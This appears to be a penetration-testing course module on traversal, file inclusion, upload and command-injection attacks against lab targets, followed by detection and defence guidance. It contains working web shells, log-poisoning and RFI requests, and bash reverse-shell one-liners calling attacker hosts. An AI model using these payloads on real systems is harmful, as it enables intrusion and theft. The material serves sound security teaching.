# Common Web Application Attacks

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 06 · Level 200 (OSCP)

> Official description: *Explore the techniques behind common web attacks, injection flaws, session
> hijacking, and the essential strategies to stop them.*

Module 05 was the map-making phase: you learned to read raw HTTP, drive an intercepting proxy,
enumerate hidden content and fingerprint a stack. This module is where that map turns into a
**foothold**. The web is the most common initial-access vector on the OSCP exam and in real
engagements, and a small family of server-side flaws accounts for most of those footholds: making the
server hand you files it should not (**directory traversal**), making it *run* files it should not
(**local and remote file inclusion**, **malicious file upload**), and making it run *operating-system
commands* it should not (**command injection**). Each one, pushed far enough, ends in code execution
on the server — a shell.

This module is deliberately scoped to **server-side** attacks that lead to execution. The two other
headline web flaws live in neighbouring modules: **SQL injection** is Module 07 and **cross-site
scripting** and the rest of the client-side family are Module 08. Here the mental shift from Module 05
is from *observing* to *acting*: every technique below is a controlled abuse of the gap between what
the application *meant* to accept (a filename, an image, a hostname to ping) and what the underlying
API it calls (`open`, `include`, `system`) will *actually* do with attacker input. The single sentence
to keep: **every one of these bugs is the same bug — untrusted input reaching a powerful sink without
validation — and your job is to find the sink, then speak its language.**

## Learning objectives

By the end of this module you should be able to:

1. **Discover and exploit directory/path traversal** to read files outside the web root, reasoning
   about the base path and relative depth, and recognise absolute-path and encoded variants.
2. **Exploit Local File Inclusion (LFI)** to disclose source and system files using PHP wrappers
   (`php://filter`, `data://`), and **escalate LFI to remote code execution** via log poisoning.
3. **Exploit Remote File Inclusion (RFI)** by including an attacker-hosted payload from a machine you
   control, and explain the `allow_url_include` precondition that makes it possible.
4. **Bypass weak file-upload validation** (content-type, extension blacklist) to plant a web shell and
   execute operating-system commands through it.
5. **Find and exploit OS command injection**, chaining and blind variants included, to run arbitrary
   commands and obtain an interactive reverse shell.
6. Explain the **shared root cause** (untrusted input reaching a dangerous sink) and apply the
   corresponding **detection and defensive controls** for each class.

## Background

### One root cause, several sinks

Every attack in this module is an instance of the same pattern. The application takes input you
control — a query-string parameter, a form field, an uploaded filename, an HTTP header — and passes it,
without adequate validation, to a **sink**: a powerful API that does something dangerous with it.

```
   attacker input  ──►  [ missing / weak validation ]  ──►  dangerous sink
   ?file=../../etc/passwd                                    readfile() / include()   → file read / code exec
   avatar=shell.php                                          move_uploaded_file()     → web shell
   ?host=127.0.0.1;id                                        system() / shell_exec()  → command execution
```

Learning the sinks is the whole game. In PHP (the stack you will meet most on the OSCP), the sinks are:

| Class | Typical sink | What attacker input does |
|-------|--------------|--------------------------|
| Path traversal | `readfile`, `fopen`, `file_get_contents` | Read arbitrary files (no execution) |
| File inclusion (LFI/RFI) | `include`, `require`, `include_once` | **Execute** PHP from a local path or remote URL |
| File upload | `move_uploaded_file` + a script-executable directory | Plant and run a web shell |
| Command injection | `system`, `exec`, `shell_exec`, `passthru`, backticks, `popen` | Run OS commands |

The same sinks exist in every language — `open`/`subprocess` in Python, `fs.readFile`/`child_process`
in Node, `File`/`Runtime.exec` in Java — so the techniques transfer; only the syntax changes.

### The methodology: find the sink, then speak its language

The workflow is identical for every class and mirrors the enumeration discipline of Module 05:

1. **Find input that influences a file, a path or a command.** Any parameter whose value looks like a
   filename (`file=`, `page=`, `path=`, `template=`, `download=`), a host/target (`host=`, `ip=`,
   `url=`), or anything the app clearly feeds to the OS or filesystem.
2. **Probe for the sink.** Send a value that would misbehave *only* if the sink is what you think:
   a `../` sequence, a PHP wrapper, a `;id` suffix, a `|whoami`. Read the response and, crucially, the
   **error messages** — a `failed to open stream` or an unexpected command in the output tells you the
   sink and often the base path.
3. **Confirm and characterise.** Is it a file read or an include? Does it append an extension? Is the
   command output returned (in-band) or must you infer it (blind)? What filters is it applying?
4. **Exploit to impact.** Read secrets, then push to **code execution** wherever the sink allows it:
   LFI→RCE via log poisoning or wrappers, a web shell via upload, a reverse shell via command
   injection.

### Directory / path traversal

A file-serving feature builds a path by concatenating a fixed base directory with a user-supplied
name — `"/var/www/files/" . $_GET['file']` — and calls `readfile()`. Because `../` means "parent
directory", a value like `../../../../etc/passwd` walks *out* of the base and reads anything the web
server's user can read:

```
  base:   /var/www/html/files/
  input:  ../../../../etc/passwd
  result: /var/www/html/files/../../../../etc/passwd   ->   /etc/passwd
```

Traversal is a **read** primitive — it discloses files (`/etc/passwd`, config files with credentials,
SSH keys, source code, application secrets) but does not by itself execute anything. The number of
`../` need only be *enough* to reach the filesystem root; extra ones are harmless, so attackers
over-shoot (`../../../../../../../../etc/passwd`). Variants to know: **absolute paths** where the app
does not prepend a base (`?file=/etc/passwd`), **URL-encoding** to dodge naive filters (`%2e%2e%2f`),
double-encoding, and the classic `....//` which survives a single non-recursive strip of `../`.

### Local File Inclusion (LFI) and Remote File Inclusion (RFI)

Inclusion looks like traversal but the sink is `include()` instead of `readfile()`, and the difference
is enormous: **`include()` executes any PHP in the file it loads.** A template loader like
`include($_GET['page'])` is an LFI if the page name is attacker-controlled.

- **Plain LFI** reads and (for non-PHP files) displays content much like traversal: `?page=/etc/passwd`.
- **PHP wrappers** turn LFI into a precision tool. `php://filter/convert.base64-encode/resource=config.php`
  returns the **base64 of a PHP file's source** instead of executing it — the standard way to steal
  source code and hard-coded secrets. `data://text/plain;base64,<payload>` and (where enabled)
  `expect://` can deliver code directly.
- **LFI → RCE via log poisoning.** If you can write attacker-controlled text into a file the server
  will later `include()` as PHP, you get execution. The classic target is the web server **access
  log**: send a request whose `User-Agent` is `<?php system($_GET['c']); ?>`, then include the log
  file (`?page=/var/log/apache2/access.log&c=id`). The log now contains PHP, and `include()` runs it.
- **RFI** is LFI where the included path is a **URL**: `?page=http://ATTACKER/shell.txt`. The server
  fetches and executes *your* file — instant RCE. RFI requires PHP's `allow_url_include=On`, which has
  been **Off by default since PHP 5.2**, so modern targets usually only allow LFI. When you do find
  RFI, host the payload on a box **you** control (in the lab, the Kali container).

```
        LFI                                   RFI
  include('/var/log/apache2/access.log')  include('http://10.0.0.1/shell.txt')
        ▲ you poisoned it earlier                 ▲ you host it; needs allow_url_include=On
        └─ local file, executed as PHP            └─ remote file, fetched and executed
```

A frequent complication: the app appends an extension, e.g. `include($_GET['page'].'.php')`. Against
older PHP a **null byte** (`%00`) truncated the suffix; that was fixed in PHP 5.3.4. Today you instead
reach for a path/wrapper that does not need the suffix, or a log/upload you control.

### Malicious file upload

An upload feature calls `move_uploaded_file()` to store what you send into a directory the web server
serves. If that directory **executes** scripts (a default for `.php` under Apache + mod_php) and the
validation can be bypassed, you upload a **web shell** — a tiny script that runs commands — and then
request it:

```php
<?php system($_GET['cmd']); ?>        // the whole web shell
```

Validation you will defeat, weakest first:

- **Client-side only** (JavaScript checks the extension) — bypass by sending the request directly
  (curl/proxy), never touching the page's JS.
- **Content-Type / MIME from the request** — the browser-supplied `Content-Type` header is
  attacker-controlled; set it to `image/jpeg` while the body is PHP.
- **Extension blacklist** — a list of banned extensions almost always misses an executable alias:
  `.phtml`, `.php5`, `.php7`, `.pht`, `.phar`, or a case variation (`.pHp`) on a case-insensitive map.
- **Magic-byte / content sniffing** — prepend a valid image header (e.g. `GIF89a;`) before the PHP so
  the file both *looks* like an image and runs as PHP.

Stronger defences (extension **allowlist**, re-encoding the image, storing outside the web root, a
random filename served with a forced non-executable type) defeat the simple paths and push you toward
chaining (e.g. upload a valid file, then an LFI to execute it).

### OS command injection

When an app builds a shell command from input — `shell_exec("ping -c 1 " . $_GET['host'])` — the shell
metacharacters in your input are interpreted by `/bin/sh`, not treated as data. You break out of the
intended command with a separator and append your own:

| Operator | Effect | Example value |
|----------|--------|---------------|
| `;` | Run the next command unconditionally | `127.0.0.1; id` |
| `\|` | Pipe; also runs your command | `127.0.0.1 \| id` |
| `&&` / `\|\|` | Run if previous succeeded / failed | `127.0.0.1 && id` |
| `` ` ` `` / `$( )` | Command substitution | `` `id` `` / `$(id)` |
| newline (`%0a`) | Command separator in many contexts | `127.0.0.1%0aid` |

If the command's output is reflected in the response it is **in-band** injection — read it directly. If
not, it is **blind**: confirm with a **time delay** (`; sleep 5` — a slow response proves execution) or
**out-of-band** (`; nslookup $(whoami).attacker` / a callback to a listener you run). Once confirmed,
upgrade a single command to a full **reverse shell**:

```bash
# on the attacker (Kali): listen
nc -lvnp 4444
# injected payload (one common form)
; bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'
```

### Session attacks and the rest of the "common" set (brief)

The official description also names **session hijacking**. The mechanics were built in Module 05:
sessions ride on a cookie, so **stealing or forging the session identifier** impersonates the user —
via network sniffing of a cookie missing `Secure`, via XSS reading a cookie missing `HttpOnly`
(Module 08), via session **fixation** (forcing a known ID on a victim), or by **predicting** a weak
ID. Other OWASP-style flaws you will meet — **IDOR / broken access control** (changing `id=1` to
`id=2` to read another user's data), **CSRF**, **SSRF**, **XXE** — share this module's root cause
(trusting attacker input) and are triaged with the same proxy-driven method. This module's hands-on
focus stays on the four server-side, execution-yielding classes above, because those are what most
often turn a web app into a shell on the OSCP.

## Technique walkthroughs

Commands below run against the lab's local custom target, the **Acme Support portal**
(`pen200-m06-webapp`), which carries the flags, with a pinned **DVWA** (`pen200-m06-dvwa`) as a
realistic second target to practise each class at selectable security levels. From the Kali attacker
you reach them by container name; from a browser + proxy on your host you reach them on loopback
(`127.0.0.1:8086` and `127.0.0.1:8088`). Output is trimmed — match its *shape*, not exact digits.

### 1. Directory traversal: read files outside the web root

The portal's download feature takes a `file` parameter. First confirm it serves the intended file,
then probe for traversal:

```bash
# intended use
curl -s 'http://pen200-m06-webapp/download.php?file=notes.txt'
# probe: climb out of the base directory to a known system file
curl -s 'http://pen200-m06-webapp/download.php?file=../../../../etc/passwd'
```

Expected — the system file leaks, which proves the sink reads an attacker-controlled path:

```
root:x:0:0:root:/root:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
...
```

Reasoning and variants:

- **Tune the depth.** Start with more `../` than you think you need; the filesystem root absorbs the
  extra. If a base path is echoed in an error, count directories exactly.
- **Try an absolute path** (`?file=/etc/passwd`) — if it works, the app did not prepend a base.
- **If a filter strips `../`,** try URL-encoding (`%2e%2e%2f`), double-encoding (`%252e%252e%252f`), or
  `....//` (which collapses to `../` after a single non-recursive strip).
- **Aim beyond `/etc/passwd`:** application config (DB creds), `/home/<user>/.ssh/id_rsa`,
  `/var/www/html/config.php` source, and in this lab a protected flag file the web root never serves.

### 2. LFI, PHP wrappers, and LFI → RCE via log poisoning

The portal's `include.php?file=` loader uses `include()`. Confirm plain LFI, then escalate.

**Plain LFI** reads files, executing any PHP in them:

```bash
curl -s 'http://pen200-m06-webapp/include.php?file=/etc/passwd'
```

**Read source with the base64 filter** — the standard way to steal source and hard-coded secrets
(`include()` would otherwise *run* a `.php` file and show nothing):

```bash
curl -s 'http://pen200-m06-webapp/include.php?file=php://filter/convert.base64-encode/resource=config.php' \
  | base64 -d
# -> the raw PHP of config.php, including any secret/key defined in it
```

**LFI → RCE by poisoning the Apache access log.** Two steps: write PHP into the log via the
`User-Agent`, then include the log so `include()` executes it:

```bash
# 1) poison: the User-Agent becomes a line in access.log
curl -s 'http://pen200-m06-webapp/' -A '<?php system($_GET["c"]); ?>'
# 2) include the log and pass a command via c=
curl -s 'http://pen200-m06-webapp/include.php?file=/var/log/apache2/access.log&c=id'
# -> uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Expected output of step 2 ends with the executed command's result (`uid=33(www-data)...`). From here a
reverse shell (see §5) gives an interactive session. If the loader **appends `.php`**, use a wrapper
that does not need the suffix or a target path you fully control; do not rely on the historic `%00`
null-byte trick (patched since PHP 5.3.4).

### 3. RFI: include a payload you host

If `allow_url_include=On`, the loader will fetch and execute a **remote** URL. Host the payload on the
Kali container (a machine you control, inside the lab network) and point the loader at it:

```bash
# on Kali: create a payload and serve it
echo '<?php system($_GET["c"]); ?>' > /tmp/evil.php
(cd /tmp && python3 -m http.server 8000) &
# trigger the include from the target, running a command
curl -s 'http://pen200-m06-webapp/include.php?file=http://pen200-m06-kali:8000/evil.php&c=id'
```

Expected: the command runs server-side (`uid=33(www-data)...`). The include fetched *your* file over
HTTP and executed it — instant RCE. **Never** host or point this at anything outside the lab; the
remote server must be one you own. Confirm the precondition if RFI fails: `allow_url_include` and
`allow_url_fopen` must both be On (check via the `config.php` source you read in §2, or a `phpinfo`).

### 4. Malicious file upload → web shell

The portal's `upload.php` is an "avatar" uploader that validates the **Content-Type** the browser
reports — which is attacker-controlled. Send a PHP web shell while claiming it is an image:

```bash
# write a minimal web shell
echo '<?php system($_GET["cmd"]); ?>' > shell.php
# upload it, but lie about the type so the MIME check passes
curl -s -F 'avatar=@shell.php;type=image/jpeg' 'http://pen200-m06-webapp/upload.php'
# the response tells you where it was stored, e.g. /uploads/shell.php
# now execute commands through it
curl -s 'http://pen200-m06-webapp/uploads/shell.php?cmd=id'
curl -s 'http://pen200-m06-webapp/uploads/shell.php?cmd=cat%20/opt/secrets/upload.flag'
```

The doorway is that the upload directory executes PHP and the only check trusted a client-supplied
header. If instead an **extension blacklist** is in force, try an executable alias the list forgot
(`shell.phtml`, `shell.php5`, `shell.pHp`); if **content sniffing** is in force, prefix the PHP with an
image magic string (`GIF89a;`). Doing the GUI version of this through Burp (intercept the upload,
change `Content-Type`, forward) is the Module 05 proxy skill applied to a real foothold — practise it
on DVWA's upload at Medium security.

### 5. OS command injection → reverse shell

The portal's `ping.php?host=` feeds `host` to a shell `ping`. Break out and append your command:

```bash
# in-band: output is reflected, so read the result directly
curl -s 'http://pen200-m06-webapp/ping.php?host=127.0.0.1;id'
curl -s --data-urlencode 'host=127.0.0.1; cat /opt/secrets/cmdi.flag' \
     'http://pen200-m06-webapp/ping.php'
```

If output were **not** reflected (blind), confirm execution another way before building a payload:

```bash
# time-based: a 5s delay proves the command ran
curl -s -o /dev/null -w '%{time_total}\n' 'http://pen200-m06-webapp/ping.php?host=127.0.0.1;sleep 5'
# out-of-band: a DNS/HTTP callback to a listener you run proves it
```

Upgrade to an **interactive reverse shell**:

```bash
# Kali: start a listener
nc -lvnp 4444
# injected payload (URL-encode when sending via GET)
host=127.0.0.1; bash -c 'bash -i >& /dev/tcp/pen200-m06-kali/4444 0>&1'
```

Mind the context: the whole string is already inside a shell command, so you rarely need quotes around
the separator; URL-encode `;`, spaces and `&` so they reach the app intact rather than being parsed as
query delimiters, and prefer `--data-urlencode` or a proxy for complex payloads.

### 6. Put it together: web app to shell

A complete first pass on an unfamiliar PHP app, in order:

```bash
# 1. Enumerate parameters that smell like a sink (from Module 05 mapping)
#    file= page= path= host= url= cmd= -> candidates for traversal/LFI/RFI/cmdi
# 2. Traversal/LFI read first (low risk, high signal): grab /etc/passwd and config source
curl -s 'http://pen200-m06-webapp/include.php?file=php://filter/convert.base64-encode/resource=config.php' | base64 -d
# 3. Convert a read primitive to execution: log poisoning, RFI, or an uploaded shell
# 4. From any web shell, go interactive with a reverse shell, then begin privilege escalation (Module 14)
```

The deliverable is a **foothold**: a documented path from an unauthenticated request to command
execution as the web server user, with each flag attributing one class. That foothold is the input to
the privilege-escalation modules later in the course.

## Tools reference

| Tool | Purpose | Key flags | One-line example |
|------|---------|-----------|------------------|
| `curl` | Send crafted requests, uploads, encoded payloads | `-s -G --data-urlencode -F -A -i` | `curl -s 'http://h/x.php?file=../../etc/passwd'` |
| Burp Suite Community | Intercept/modify uploads and injections; Repeater | Proxy, Repeater, Intruder | intercept upload, edit `Content-Type` |
| `ffuf` / `gobuster` | Find parameters and the upload dir / shell path | `-u FUZZ -w -mc` | `ffuf -u 'http://h/view.php?FUZZ=x' -w params` |
| `nc` (netcat) | Catch a reverse shell | `-lvnp <port>` | `nc -lvnp 4444` |
| `python3 -m http.server` | Host an RFI payload / serve files from Kali | `<port>` | `python3 -m http.server 8000` |
| `base64` | Decode `php://filter` output; encode `data://` payloads | `-d` | `... \| base64 -d` |
| `wfuzz` / Burp Intruder | Fuzz traversal depth, LFI paths, extensions | wordlist + marker | fuzz `../` depth and `/etc/*` paths |
| LFI/traversal wordlists | Candidate files to read (SecLists) | — | `SecLists/.../LFI/*`, `.../traversal/*` |
| DVWA | Practise each class at low/medium/high security | web UI, `security` cookie | set security to Medium, repeat the attack |

## Common pitfalls

- **Confusing a read with an include.** `readfile`/traversal only *discloses* files; `include` *runs*
  PHP. Using `php://filter` on a traversal sink, or expecting `/etc/passwd` to "execute", wastes time.
  Identify the sink first.
- **Forgetting the extension suffix.** If the app appends `.php`, a plain `/etc/passwd` fails silently.
  Read the error, then switch to a wrapper or a controlled file; do not count on the `%00` null byte
  (dead since PHP 5.3.4).
- **Assuming RFI when only LFI exists.** `allow_url_include` is Off by default on modern PHP. If the
  remote include "does nothing", confirm the setting from the config source before chasing it; pivot to
  log poisoning or upload instead.
- **Letting the query string eat your payload.** Unencoded `;`, `&`, spaces and `#` are parsed as URL
  syntax, not passed to the app. Use `--data-urlencode`, encode by hand, or send via a proxy.
- **Uploading a shell to a directory that does not execute PHP.** If `/uploads/` is served static or
  stripped of the PHP handler, the shell downloads as text. Confirm execution with a trivial
  `<?php echo 7*7; ?>` before assuming the bypass worked.
- **Declaring "no command injection" because output is blank.** Many sinks are blind. Prove execution
  with `sleep`/time or an out-of-band callback before giving up.
- **Over-trusting a single traversal depth.** `../../etc/passwd` failing does not mean the bug is
  absent — the base was deeper than two levels. Over-shoot the `../` count.
- **Testing anything you do not own.** Every technique here is only legal against the lab targets you
  run. Point them at a third-party site and it is an attack, not a lab.

## Detection and mitigation

These are server-side attacks that leave clear traces in request and error logs, and each class has a
well-understood fix that removes the root cause rather than filtering symptoms.

**How defenders detect it**

- **Traversal / LFI** show `../`, `%2e%2e`, `....//`, absolute paths (`/etc/passwd`), and PHP wrappers
  (`php://`, `data://`, `expect://`) in request parameters — high-signal patterns in access logs and
  WAF signatures. Spikes of `failed to open stream` / `No such file or directory` in the PHP error log
  betray someone probing paths. **Log poisoning** shows up as PHP tags (`<?php`) inside the
  `User-Agent`, `Referer` or request path recorded in the access log.
- **RFI** shows a URL (`http://`, `ftp://`) as a parameter value and an **outbound** fetch from the web
  server to an unexpected host — egress monitoring and the access log both catch it.
- **Malicious upload** shows a write to a web-served directory followed by **requests to a newly
  created script** there, often with a `cmd=`/`c=` parameter; file-integrity monitoring on the upload
  directory and alerts on new executable files flag it.
- **Command injection** shows shell metacharacters (`;`, `|`, `&&`, `` ` ``, `$(`) in parameters, and
  on the host, the web server process spawning unexpected children (`sh -c`, `id`, `whoami`, `bash
  -i`, `nc`) — EDR/auditd process-creation telemetry is decisive, as is an unexplained outbound TCP
  connection (a reverse shell).

**How defenders fix it (root cause, per class)**

- **Traversal/LFI:** never build a filesystem path from raw input. Map requests to an **allowlist** of
  known files/IDs; if a name must be used, `basename()` it, resolve with `realpath()` and verify the
  result stays inside the intended base directory; disable dangerous wrappers
  (`allow_url_include=Off`, `allow_url_fopen=Off`) and constrain PHP with `open_basedir`. Prefer APIs
  that read, not `include()`, for data files.
- **RFI:** keep `allow_url_include` **Off** (the default); never pass user input to `include`/`require`;
  restrict outbound egress from the web tier.
- **Upload:** validate with an **extension allowlist** (not a blacklist) *and* verify content;
  re-encode images; store uploads **outside the web root** or in a bucket; serve them from a path with
  the script handler removed and a forced `Content-Type`/`Content-Disposition`; generate random
  filenames.
- **Command injection:** do not call a shell with concatenated input. Use the language's
  **argument-array** APIs (`pcntl_exec`, `subprocess.run([...], shell=False)`, `ProcessBuilder`) so
  input is a single argument, never parsed by `/bin/sh`; if a shell is unavoidable, strictly allowlist
  and escape (`escapeshellarg`), but prefer avoiding the shell entirely.
- **Cross-cutting:** run the web process as a **least-privileged** user, deploy a WAF for defence in
  depth (not as the primary control), generic error pages, and alerting on the telemetry above.

## Key takeaways

1. **One root cause, several sinks.** Every attack here is untrusted input reaching a dangerous sink
   (`readfile`, `include`, `move_uploaded_file`, `system`). Find the sink, then speak its language.
2. **Traversal reads; inclusion executes.** `../../etc/passwd` through `readfile` discloses files;
   the same idea through `include()` runs PHP — and PHP wrappers and log poisoning turn LFI into RCE.
3. **RFI is rarer but instant RCE** — it needs `allow_url_include=On`; when present, host the payload
   on a machine you control.
4. **File upload is a foothold when validation is weak** — defeat client-side, Content-Type, and
   blacklist checks, plant a web shell, and execute. Confirm the directory actually runs PHP.
5. **Command injection turns a parameter into a shell** — break out with `;`/`|`/`` ` ``, confirm blind
   cases with time or out-of-band, then upgrade to a reverse shell.
6. **The fixes remove the root cause** — allowlists, argument-array APIs, uploads outside the web root,
   disabled wrappers, least privilege — while WAFs and logging provide detection and depth.

## Further reading

Public references only.

- OWASP Top Ten — *A01 Broken Access Control*, *A03 Injection*, *A08 Software and Data Integrity*:
  https://owasp.org/www-project-top-ten/
- OWASP Web Security Testing Guide — *Testing for Path Traversal (WSTG-ATHZ-01)*, *Local/Remote File
  Inclusion*, *File Upload (WSTG-BUSL-09)*, *Command Injection (WSTG-INPV-12)*:
  https://owasp.org/www-project-web-security-testing-guide/
- OWASP Cheat Sheets — *File Upload*, *OS Command Injection Defense*, *Input Validation*:
  https://cheatsheetseries.owasp.org/
- PHP manual — *Supported protocols and wrappers* (`php://filter`, `data://`) and *filesystem security*:
  https://www.php.net/manual/en/wrappers.php and https://www.php.net/manual/en/security.filesystem.php
- PayloadsAllTheThings — *Directory Traversal*, *File Inclusion*, *Upload Insecure Files*, *Command
  Injection*: https://github.com/swisskyrepo/PayloadsAllTheThings
- DVWA documentation and source: https://github.com/digininja/DVWA
- MITRE ATT&CK — *Exploit Public-Facing Application* (T1190), *Server Software Component: Web Shell*
  (T1505.003), *Command and Scripting Interpreter* (T1059): https://attack.mitre.org/
- MITRE CWE — CWE-22 (Path Traversal), CWE-98 (File Inclusion), CWE-434 (Unrestricted Upload),
  CWE-78 (OS Command Injection): https://cwe.mitre.org/
